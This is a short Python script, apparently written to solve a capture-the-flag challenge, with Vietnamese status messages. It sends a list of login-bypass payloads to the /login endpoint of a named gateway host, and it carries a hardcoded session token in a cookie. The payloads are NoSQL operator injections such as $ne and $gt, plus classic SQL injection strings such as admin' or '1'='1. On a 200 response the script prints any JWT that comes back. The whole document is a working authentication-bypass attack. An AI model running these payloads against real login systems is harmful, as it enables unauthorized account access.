import requests

BASE_URL = "http://gateway.sanchoi.iahn.hanoi.vn:30038"
AUTH_TOKEN = "eyJleHAiOjE3NzU4NzU2NzQsInJvdXRlIjoidGVhbS0xMC05LXdoYXRhYm9yaW5ndGhpbmctMTc3NTg3Mzg2NSJ9.Pq3lcj79e6E2sxnXgZfrLckrDBCsz-v4esZghPISzok"

session = requests.Session()
session.cookies.set("FCTF_Auth_Token", AUTH_TOKEN)

payloads = [
    {"username": "admin", "password": {"$ne": "null"}},
    {"username": {"$gt": ""}, "password": {"$gt": ""}},
    {"username": "admin", "password": {"$gt": ""}},
    {"username": "admin' --", "password": "1"},
    {"username": "admin' or '1'='1", "password": "1"},
]

print("[*] Thử các kỹ thuật bypass login (NoSQL/SQL Injection)...")

for p in payloads:
    print(f"--- Payload: {p} ---")
    try:
        response = session.post(f"{BASE_URL}/login", json=p)
        print(f"Status: {response.status_code}")
        print(f"Body: {response.text}")
        if response.status_code == 200:
            print("[!!!!] THÀNH CÔNG!")
            print(f"JWT: {response.json().get('token')}")
    except Exception as e:
        print(f"Error: {e}")
